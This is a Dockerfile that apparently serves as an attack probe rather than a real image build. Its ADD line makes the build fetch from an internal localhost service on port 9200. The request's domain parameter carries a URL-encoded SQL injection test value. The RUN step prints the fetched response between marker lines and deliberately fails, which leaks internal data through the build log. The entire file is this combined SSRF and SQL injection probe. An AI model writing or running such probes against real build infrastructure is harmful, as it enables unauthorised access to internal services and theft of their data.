# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain%5B%5D=nickshop.marsdot.uz&domain%5B%5D=%27%20AND%20%271%27%3D%272&_cb=903682701 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 500 /out 2>&1; echo; echo PROBE_END; exit 1'
